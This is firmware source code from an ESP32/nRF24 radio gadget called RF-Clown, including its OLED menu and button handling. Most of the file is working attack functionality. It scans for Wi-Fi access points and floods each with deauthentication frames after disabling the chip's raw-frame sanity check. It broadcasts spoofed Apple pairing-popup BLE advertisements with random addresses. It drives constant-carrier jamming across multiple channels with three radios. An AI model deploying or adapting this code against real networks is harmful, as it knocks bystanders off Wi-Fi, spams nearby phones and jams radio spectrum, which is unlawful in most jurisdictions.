/* ____________________________kMenuLabels
   This software is licensed under the MIT License:
   https://github.com/cifertech/rfclown
   ________________________________________ */
   
#include "setting.h"
#include "config.h"

#define DEAUTH_PACKET_SIZE 26
#define DEAUTH_CHANNEL_MAX 13
#define DEAUTH_BURST_COUNT 16
#define MAX_AP_SCAN 20

static wifi_ap_record_t scanned_aps[MAX_AP_SCAN];
static uint16_t scanned_ap_count = 0;

byte channelGroup_1[] = {2, 5, 8, 11};
byte channelGroup_2[] = {26, 29, 32, 35};
byte channelGroup_3[] = {80, 83, 86, 89};

volatile bool ChangeRequested  = false;
volatile bool ChangeRequested1 = false;
volatile bool ChangeRequested2 = false;

unsigned long lastPressTime = 0;
const unsigned long debounceDelay = 200;

OperationMode current_Mode = WiFi_MODULE;
volatile Operation current = DEACTIVE_MODE;

BLEAdvertising *pAdvertising;

extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) {
  return 0;
}

// Deauth frame template (26 bytes)
uint8_t deauthPacket[DEAUTH_PACKET_SIZE] = {
  0xC0, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0xF0, 0xFF, 0x02, 0x00
};

void scanAPs() {
  initDeauth();
  scanned_ap_count = 0;   // <-- reset before scan
  esp_err_t err = esp_wifi_scan_start(NULL, true);
  if (err != ESP_OK) {
    Serial.printf("scan_start failed: %d\n", err);
    return;
  }
  scanned_ap_count = MAX_AP_SCAN;   // <-- set max before get
  err = esp_wifi_scan_get_ap_records(&scanned_ap_count, scanned_aps);
  if (err != ESP_OK) {
    Serial.printf("scan_get_ap_records failed: %d\n", err);
    scanned_ap_count = 0;
    return;
  }
  Serial.printf("scan found %d APs\n", scanned_ap_count);
}

void deauthAllAPs() {
  scanAPs();
  for (int i = 0; i < scanned_ap_count; i++) {
    uint8_t* bssid = scanned_aps[i].bssid;
    uint8_t ch = scanned_aps[i].primary;
    sendDeauth(bssid, ch);
  }
}

static bool wifiInit = false;
void initDeauth() {
  if (!wifiInit) {
    Serial.printf("initDeauth()\n");
    powerDownRadios();
    delay(10);
    
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_err_t err = esp_wifi_init(&cfg);
    if (err != ESP_OK) {
      Serial.printf("Failed to initialize WiFi\n", err);
      delay(1);
      return;
    }
    err = esp_wifi_set_mode(WIFI_MODE_STA);
    if (err != ESP_OK) {
      Serial.printf("Failed to set WiFi mode\n", err);
      delay(1);
      return;
    }
    err = esp_wifi_start();
    if (err != ESP_OK) {
      Serial.printf("Failed to start WiFi\n", err);
      delay(1);
      return;
    }
    wifiInit = true;
  }
}

void deinitDeauth() {
  if (wifiInit) {
    Serial.printf("deinitDeauth()\n");
    esp_err_t err = esp_wifi_stop();
    if (err != ESP_OK) {
      Serial.printf("Failed to stop WiFi\n", err);
    }
    // Wait for STA_STOP event, or wait a short time
    delay(100);
    err = esp_wifi_deinit();
    if (err != ESP_OK) {
      Serial.printf("Failed to deinitialize WiFi\n", err);
      delay(1);
    }
    wifiInit = false;
  }
}

void sendDeauth(uint8_t* bssid, uint8_t channel) {
    initDeauth();
    memcpy(&deauthPacket[10], bssid, 6); // Station address
    memcpy(&deauthPacket[16], bssid, 6); // AP address
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    for (int i = 0; i < DEAUTH_BURST_COUNT; i++) {
        esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, deauthPacket, DEAUTH_PACKET_SIZE, true);
        if (err != ESP_OK) {
            //Serial.printf("Failed to send deauth packet: %d\n", err);
        } else {
            //Serial.printf("Deauth packet sent to BSSID %02X:%02X:%02X:%02X:%02X:%02X on channel %d\n",
            //              bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5], channel);
        }
        delay(1);
    }
}

void broadcastDeauth() {
  initDeauth();
  // broadcast deauth on all channels (or scan first to get BSSIDs)
  for (int ch = 1; ch <= DEAUTH_CHANNEL_MAX; ch++) {
    esp_err_t err = esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    if (err != ESP_OK) {
      Serial.printf("Failed to set WiFi channel\n", err);
      return;
    }
    err = esp_wifi_80211_tx(WIFI_IF_STA, deauthPacket, DEAUTH_PACKET_SIZE, true);
    if (err != ESP_OK) Serial.printf("tx err: %d\n", err);
    delay(1);
  }
}

// Apple proximity pairing payloads (31 bytes each)
static const uint8_t data_airpods[] = {
  0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x02, 0x20, 0x75,
  0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x12,
  0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00
};

static const uint8_t data_airpods_pro[] = {
  0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x0e, 0x20, 0x75,
  0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x12,
  0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00
};

static const uint8_t data_airpods_max[] = {
  0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x0a, 0x20, 0x75,
  0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x12,
  0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00
};

static const uint8_t data_airpods_gen2[] = {
  0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x0f, 0x20, 0x75,
  0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x12,
  0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00
};

static const uint8_t data_beats_solo_pro[] = {
  0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x0c, 0x20, 0x75,
  0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x12,
  0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00
};

static const uint8_t data_apple_tv_setup[] = {
  0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x01, 0x20, 0x75,
  0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x12,
  0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00
};

struct ApplePayload {
  const uint8_t* data;
  size_t len;
};

static const ApplePayload apple_payloads[] = {
  {data_airpods, sizeof(data_airpods)},
  {data_airpods_pro, sizeof(data_airpods_pro)},
  {data_airpods_max, sizeof(data_airpods_max)},
  {data_airpods_gen2, sizeof(data_airpods_gen2)},
  {data_beats_solo_pro, sizeof(data_beats_solo_pro)},
  {data_apple_tv_setup, sizeof(data_apple_tv_setup)},
};
static const int apple_payload_count = sizeof(apple_payloads) / sizeof(apple_payloads[0]);
static bool bleInit = false;

void initBLESpam() {
  if (!bleInit) {
    Serial.printf("initBLESpam()\n");
    powerDownRadios();
    delay(10);

    if (pAdvertising) {
      // Stack already initialized — just restart advertising
      pAdvertising->start();
    } else {
      // First time — full init
      BLEDevice::init(getRandomBLEName());
      BLEServer *pServer = BLEDevice::createServer();
      if (!pServer) {
        Serial.printf("Failed to create BLE server\n");
        delay(1);
        return;
      }
      pAdvertising = pServer->getAdvertising();
      if (!pAdvertising) {
        Serial.printf("Failed to get BLE advertising\n");
        delay(1);
        return;
      }
      esp_err_t err = esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);
      if (err != ESP_OK) {
        Serial.printf("Failed to set BLE tx power\n");
        delay(1);
        return;
      }
      pAdvertising->start();
    }
    bleInit = true;
  }
}

void deinitBLESpam() {
  if (bleInit) {
    Serial.printf("deinitBLESpam()\n");
    if (pAdvertising) {
      pAdvertising->stop();   // stop advertising, but keep stack alive
    }
    // Don't call BLEDevice::deinit() — it breaks re-init
    bleInit = false;          // mark as "not advertising"
  }
}

void sendApplePayload() {
  initBLESpam();

  static unsigned long lastUpdate = 0;
  if (millis() - lastUpdate < 100) return;
  lastUpdate = millis();

  esp_bd_addr_t dummy_addr = {0};
  for (int i = 0; i < 6; i++) dummy_addr[i] = random(256);

  int idx = random(apple_payload_count);
  BLEAdvertisementData advData;
  advData.setFlags(0x06);
  advData.setName(getRandomBLEName());  
  advData.addData(std::string((char*)apple_payloads[idx].data, apple_payloads[idx].len));

  if (!pAdvertising) return;

  BLEAdvertisementData scanResp;
  scanResp.setName(getRandomBLEName());

  pAdvertising->stop();
  pAdvertising->setDeviceAddress(dummy_addr, BLE_ADDR_TYPE_RANDOM);
  pAdvertising->setAdvertisementData(advData);
  pAdvertising->setScanResponseData(scanResp);
  pAdvertising->start();
  Serial.printf("sendApplePayload passed through\n");
}

const char* getRandomBLEName() {
  static const char* names[] = {
    "AirPods Pro",
    "AirPods Max",
    "AirPods 3",
    "Beats Studio",
    "Apple TV",
    "Apple Watch",
    "JBL Flip 6",
    "Bose QuietComfort",
    "Sony WH-1000XM5",
    "Galaxy Buds",
    "Pixel Buds",
    "Magic Mouse",
    "Magic Keyboard",
    "Tile Tracker",
    "SmartTag",
    "Powerbeats Pro",
    "WTF IS THIS?",
  };
  const int count = sizeof(names) / sizeof(names[0]);
  return names[random(count)];
}


void IRAM_ATTR handleButton() {
  unsigned long currentTime = millis();
  if (currentTime - lastPressTime > debounceDelay) {
    ChangeRequested = true;
    lastPressTime = currentTime;
  }
}

void IRAM_ATTR handleButton1() {
  unsigned long currentTime = millis();
  if (currentTime - lastPressTime > debounceDelay) {
    ChangeRequested1 = true;
    lastPressTime = currentTime;
  }
}

void IRAM_ATTR handleButton2() {
  unsigned long currentTime = millis();
  if (currentTime - lastPressTime > debounceDelay) {
    if (current == DEACTIVE_MODE) current = ACTIVE_MODE;
    else                          current = DEACTIVE_MODE;
    lastPressTime = currentTime;
  }
}

void configure_Radio(RF24 &radio, const byte *channels, size_t size) {
  configureNrf(radio);
  radio.printPrettyDetails();
  for (size_t i = 0; i < size; i++) {
    radio.setChannel(channels[i]);
    radio.startConstCarrier(RF24_PA_MAX, channels[i]);
  }
}

void initialize_MultiMode() {
  if (RadioA.begin()) {
    configure_Radio(RadioA, channelGroup_1, sizeof(channelGroup_1));
  }
  if (RadioB.begin()) {
    configure_Radio(RadioB, channelGroup_2, sizeof(channelGroup_2));
  }
  if (RadioC.begin()) {
    configure_Radio(RadioC, channelGroup_3, sizeof(channelGroup_3));
  }
}

void powerDownRadios() {
  RadioA.powerDown();
  RadioB.powerDown();
  RadioC.powerDown();
}

void initialize_Radios() {
  if (current == ACTIVE_MODE && current_Mode != BLE_SPAM_MODULE && current_Mode != DEAUTH_MODULE) {
    initialize_MultiMode();
  } else if (current == DEACTIVE_MODE) {
    powerDownRadios();
    delay(100);
  }
}

static const uint8_t HEADER_H = 12;
static const uint8_t PAD      = 6;
static const uint8_t CARD_H   = 36;
static const uint8_t RADIUS   = 3;
static const uint8_t DOT_Y    = 64 - 6;

static const char* kMenuLabels[] = {
  "WiFi", "Video TX", "RC", "BLE", "Bluetooth", "USB Wireless", "Zigbee", "NRF24", "Deauth", "BLE Spam"
};
static const int kMenuCount = sizeof(kMenuLabels)/sizeof(kMenuLabels[0]);

static int menuIndexFromMode(OperationMode m) {
  switch (m) {
    case WiFi_MODULE:         return 0;
    case VIDEO_TX_MODULE:     return 1;
    case RC_MODULE:           return 2;
    case BLE_MODULE:          return 3;
    case Bluetooth_MODULE:    return 4;
    case USB_WIRELESS_MODULE: return 5;
    case ZIGBEE_MODULE:       return 6;
    case NRF24_MODULE:        return 7;
    case DEAUTH_MODULE:        return 8;
    case BLE_SPAM_MODULE:     return 9;
    default: return 0;
  }
}
static OperationMode modeFromMenuIndex(int idx) {
  switch (idx) {
    case 0: return WiFi_MODULE;
    case 1: return VIDEO_TX_MODULE;
    case 2: return RC_MODULE;
    case 3: return BLE_MODULE;
    case 4: return Bluetooth_MODULE;
    case 5: return USB_WIRELESS_MODULE;
    case 6: return ZIGBEE_MODULE;
    case 7: return NRF24_MODULE;
    case 8: return DEAUTH_MODULE;
    case 9: return BLE_SPAM_MODULE;
    default: return WiFi_MODULE;
  }
}

void spectrum() {
  const uint8_t HDR_H = 10;
  const int TOP = HDR_H + 12;
  const int BOT = SCREEN_H - 2;
  const int H   = BOT - TOP;
  const int STRIDE = 3;
  const int BINS   = SCREEN_W / STRIDE;
  const int BAR_W  = 1;
  static uint8_t h[BINS];
  static int8_t  v[BINS];
  static bool init = false;
  if (!init) {
    for (int i = 0; i < BINS; ++i) {
      h[i] = random(0, H + 1);
      v[i] = random(-2, 3);
    }
    init = true;
  }
  for (int i = 0; i < BINS; ++i) {
    int8_t a = (int8_t)random(-1, 2);
    v[i] += a;
    if (v[i] > 3) v[i] = 3;
    if (v[i] < -3) v[i] = -3;
    int16_t nh = (int16_t)h[i] + v[i];
    if (nh < 0) {
      nh = 0;
      v[i] = -(v[i] * 3) / 4;
      if (v[i] == 0) v[i] = 1;
    } else if (nh > H) {
      nh = H;
      v[i] = -(v[i] * 3) / 4;
      if (v[i] == 0) v[i] = -1;
    }
    h[i] = (uint8_t)nh;
  }
  for (int i = 0; i < BINS; ++i) {
    int x  = i * STRIDE;
    int bh = h[i];
    if (bh <= 0) continue;
    int y  = BOT - bh;
    u8g2.drawVLine(x, y, bh);
  }
  u8g2.sendBuffer();
}

static void drawHeaderBar() {
  const uint8_t W = 128;
  const uint8_t H = HEADER_H;
  const uint8_t TXT_Y = 2;
  u8g2.setDrawColor(1);
  u8g2.drawBox(0, 0, W, H);
  u8g2.setFont(FONT_SMALL);
  u8g2.setDrawColor(0);
  u8g2.drawStr(PAD, TXT_Y, "RF-Clown");
  const char* ver = "v2.0.5";
  int vw = u8g2.getStrWidth(ver);
  u8g2.drawStr(W - vw - 4, TXT_Y, ver);
  u8g2.setDrawColor(1);
  u8g2.drawHLine(0, H - 1, W);
}

static void drawPillOutline(int x,int y,int w,int h){
  if (h & 1) h--; if (y & 1) y--;
  u8g2.drawRFrame(x, y, w, h, h/2);
}
static void drawPillKnob(int x,int y,int w,int h,float pos){
  if (h & 1) h--; if (y & 1) y--;
  int r=h/2, cxL=x+r, cxR=x+w-r-1, cy=y+r;
  int cx=(int)lroundf(cxL + (cxR - cxL)*pos);
  int knob = max(2, r-3);
  u8g2.drawDisc(cx, cy, knob);
}
static void drawPillToggle(int x,int y,int w,int h,bool on){
  drawPillOutline(x,y,w,h);
  drawPillKnob(x,y,w,h, on?0.0f:1.0f);
}

static void drawPaginationDots(int active){
  int totalW = (kMenuCount * 6) - 2;
  int startX = (128 - totalW) / 2;
  for (int i=0;i<kMenuCount;i++) {
    int x = startX + i*6;
    if (i == active) u8g2.drawDisc(x, DOT_Y, 2);
    else             u8g2.drawCircle(x, DOT_Y, 2);
  }
}

static void drawCardAtCenter(int centerX, int menuIndex){
  const char* label = kMenuLabels[menuIndex];
  const int W = 128;
  const int w = W - PAD*2;
  const int x = centerX - w/2;
  const int y = HEADER_H + 4;
  u8g2.setDrawColor(0);
  u8g2.drawBox(x+1, y+1, w-2, CARD_H-2);
  u8g2.setDrawColor(1);
  u8g2.drawRFrame(x, y, w, CARD_H, RADIUS);
  u8g2.setFont(FONT_MEDIUM);
  u8g2.setCursor(x + 12, y + 4);
  u8g2.print(label);
  bool isThisFocus = (modeFromMenuIndex(menuIndex) == current_Mode);
  bool isActive    = (isThisFocus && current == ACTIVE_MODE);
  const char* status = isActive ? "ACTIVE" : "DEACTIVE";
  u8g2.setFont(FONT_SMALL);
  u8g2.setCursor(x + 12, y + 16);
  u8g2.print(status);
  bool isOn = (modeFromMenuIndex(menuIndex) == current_Mode) && (current == ACTIVE_MODE);
  const int pillW=24, pillH=14;
  const int pillY=(y + ((CARD_H-pillH)/2)) & ~1;
  drawPillToggle(x + w - pillW - 10, pillY, pillW, pillH, isOn);
}

static void renderStaticMenu(int focusIndex) {
  u8g2.clearBuffer();
  drawHeaderBar();
  drawCardAtCenter(128 / 2, focusIndex);
  drawPaginationDots(focusIndex);
  u8g2.sendBuffer();
}

static void animateToMenu(int fromIdx, int toIdx) {
  const int W = 128;
  const int STEPS = 14;
  const uint8_t DT = 10;
  const int dir = (toIdx > fromIdx) ? -1 : 1;
  for (int s = 0; s <= STEPS; s++) {
    float t = (float)s / (float)STEPS;
    float e = (t < 0.5f) ? 4.0f*t*t*t : 1.0f - powf(-2.0f*t + 2.0f, 3)/2.0f;
    int shift = (int)(e * W + 0.5f);
    int centerFrom = (W/2) + (-dir * shift);
    int centerTo   = (W/2) + ( dir * (W - shift));
    u8g2.clearBuffer();
    drawHeaderBar();
    drawCardAtCenter(centerFrom, fromIdx);
    drawCardAtCenter(centerTo,   toIdx);
    drawPaginationDots(toIdx);
    u8g2.sendBuffer();
    delay(DT);
  }
  renderStaticMenu(toIdx);
}

static void animateToggleKnobForFocus(int focusIdx, bool fromActive, bool toActive){
  float start = (fromActive ? 0.0f : 1.0f);
  float end   = (toActive   ? 0.0f : 1.0f);
  const int STEPS = 10;
  const uint8_t FRAME_MS = 12;
  for (int s=0; s<=STEPS; s++){
    float t = (float)s / (float)STEPS;
    float e = (t < 0.5f) ? 2.0f*t*t : 1.0f - powf(-2.0f*t + 2.0f, 2)/2.0f;
    float p = start + (end - start) * e;
    u8g2.clearBuffer();
    drawHeaderBar();
    const int W = 128;
    const int w = W - PAD*2;
    const int x = W/2 - w/2;
    const int y = HEADER_H + 4;
    u8g2.setDrawColor(0);
    u8g2.drawBox(x+1, y+1, w-2, CARD_H-2);
    u8g2.setDrawColor(1);
    u8g2.drawRFrame(x, y, w, CARD_H, RADIUS);
    u8g2.setFont(FONT_MEDIUM); u8g2.setCursor(x+12, y+4);  u8g2.print(kMenuLabels[focusIdx]);
    u8g2.setFont(FONT_SMALL);  u8g2.setCursor(x+12, y+16); u8g2.print("----");
    const int pillW=24, pillH=14;
    const int pillY=(y + ((CARD_H-pillH)/2)) & ~1;
    const int pillX=x + w - pillW - 10;
    drawPillOutline(pillX, pillY, pillW, pillH);
    drawPillKnob(pillX, pillY, pillW, pillH, p);
    drawPaginationDots(focusIdx);
    u8g2.sendBuffer();
    delay(FRAME_MS);
  }
  renderStaticMenu(focusIdx);
}

void update_OLED() {
  int focus = menuIndexFromMode(current_Mode);
  renderStaticMenu(focus);
}

void menuPrev() {
  int fromIdx = menuIndexFromMode(current_Mode);
  int toIdx   = (fromIdx == 0) ? (kMenuCount - 1) : (fromIdx - 1);
  current_Mode = modeFromMenuIndex(toIdx);
  animateToMenu(fromIdx, toIdx);
}
void menuNext() {
  int fromIdx = menuIndexFromMode(current_Mode);
  int toIdx   = (fromIdx == (kMenuCount - 1)) ? 0 : (fromIdx + 1);
  current_Mode = modeFromMenuIndex(toIdx);
  animateToMenu(fromIdx, toIdx);
}
void menuToggleActive() {
  int focus = menuIndexFromMode(current_Mode);
  bool wasActive = (current == ACTIVE_MODE);
  current = wasActive ? DEACTIVE_MODE : ACTIVE_MODE;
  animateToggleKnobForFocus(focus, wasActive, !wasActive);
}

void checkMode() {
  if (ChangeRequested) {
    ChangeRequested = false;
    current_Mode = static_cast<OperationMode>((current_Mode == 0) ? 9 : (current_Mode - 1));
  } else if (ChangeRequested1) {
    ChangeRequested1 = false;
    current_Mode = static_cast<OperationMode>((current_Mode + 1) % 10);
  }
}

void setup() {
  Serial.begin(115200);
  neopixelSetup();
  initialize_MultiMode();
  Wire.begin();
  Wire.setClock(400000);
  u8g2.begin();
  u8g2.setBusClock(400000);
  u8g2.setFont(FONT_SMALL);
  u8g2.setDrawColor(1);
  u8g2.setFontPosTop();
  esp_bt_controller_deinit();
  esp_wifi_stop();
  esp_wifi_deinit();
  esp_wifi_disconnect();
  pinMode(PIN_BTN_L,  INPUT_PULLUP);
  pinMode(PIN_BTN_R, INPUT_PULLUP);
  pinMode(PIN_BTN_S, INPUT_PULLUP);
  attachInterrupt(digitalPinToInterrupt(PIN_BTN_L),  handleButton,  FALLING);
  attachInterrupt(digitalPinToInterrupt(PIN_BTN_R), handleButton1, FALLING);
  attachInterrupt(digitalPinToInterrupt(PIN_BTN_S), handleButton2, FALLING);
  initialize_Radios();
  conf();
  update_OLED();
}

void setModeColour(OperationMode mode) {
  switch (mode) {
    case WiFi_MODULE:         setNeoPixelColour("blue");   break;
    case VIDEO_TX_MODULE:     setNeoPixelColour("cyan");   break;
    case RC_MODULE:           setNeoPixelColour("yellow"); break;
    case BLE_MODULE:          setNeoPixelColour("green");  break;
    case Bluetooth_MODULE:    setNeoPixelColour("purple"); break;
    case USB_WIRELESS_MODULE: setNeoPixelColour("white");  break;
    case ZIGBEE_MODULE:       setNeoPixelColour("red");    break;
    case NRF24_MODULE:        setNeoPixelColour("orange");   break;
    case DEAUTH_MODULE:       setNeoPixelColour("pink"); break;
    case BLE_SPAM_MODULE:     setNeoPixelColour("brown"); break;
    default:                  setNeoPixelColour("null");   break;
  }
}

void loop() {
  
  checkMode();
  
  static Operation     lastActivity = current;
  static OperationMode lastFocus    = current_Mode;
  static unsigned long lastModeChange = 0;
  static const unsigned long MODE_SETTLE_MS = 500;

  // Detect mode change and reset the settle timer
  if (current_Mode != lastFocus) {
    lastFocus = current_Mode;
    lastModeChange = millis();
    // Don't do anything else yet — wait for the mode to settle
    return;
  }

  // Wait until the mode has been stable for MODE_SETTLE_MS
  if (millis() - lastModeChange < MODE_SETTLE_MS) {
    return;
  }

  // Mode has settled — now do the heavy deinit/init for the new mode
  static OperationMode settledMode = (OperationMode)255;
  if (current_Mode != settledMode) {

    if (settledMode == DEAUTH_MODULE) {
      deinitDeauth();
    }

    if (settledMode == BLE_SPAM_MODULE) {
      deinitBLESpam();
    }

    // Reconfigure radios for the new mode
    initialize_Radios();

    int fromIdx = menuIndexFromMode(lastFocus);
    int toIdx   = menuIndexFromMode(current_Mode);

    animateToMenu(fromIdx, toIdx);
    settledMode = current_Mode;

    bool nowActive = (current == ACTIVE_MODE);
    if (nowActive) {
      setModeColour(current_Mode); // active = color
    } else {
      setNeoPixelColour("null");    // inactive = off
    }

    return;
  }

  if (current != lastActivity) {
    initialize_Radios();
    int  focus     = menuIndexFromMode(current_Mode);
    bool wasActive = (lastActivity == ACTIVE_MODE);
    bool nowActive = (current      == ACTIVE_MODE);
    animateToggleKnobForFocus(focus, wasActive, nowActive);
    lastActivity = current;

    if (nowActive) {
      setModeColour(current_Mode); // active = color
    } else {
      setNeoPixelColour("null");    // inactive = off
    }

    return;
  }

  if (current == ACTIVE_MODE) {

    if (current_Mode == DEAUTH_MODULE) {
      deauthAllAPs();
      return;
    }

    if (current_Mode == BLE_SPAM_MODULE) {
      sendApplePayload();
      return;
    }

    byte c1 = pickChannelForRadio(current_Mode, 0);
    byte c2 = pickChannelForRadio(current_Mode, 1);
    byte c3 = pickChannelForRadio(current_Mode, 2);

    // Parallel multichannel jamming: each radio picks from its own
    // disjoint slice of the active mode's channel list, so the three
    // radios always transmit on three different frequencies.
    RadioA.setChannel(c1);
    RadioB.setChannel(c2);
    RadioC.setChannel(c3);

    // Print the channels to the serial monitor for debugging purposes
    // Don't forget to comment out or remove this line in production to avoid flooding the serial output
    // Serial.printf("A:%d B:%d C:%d\n", c1, c2, c3);
  }
}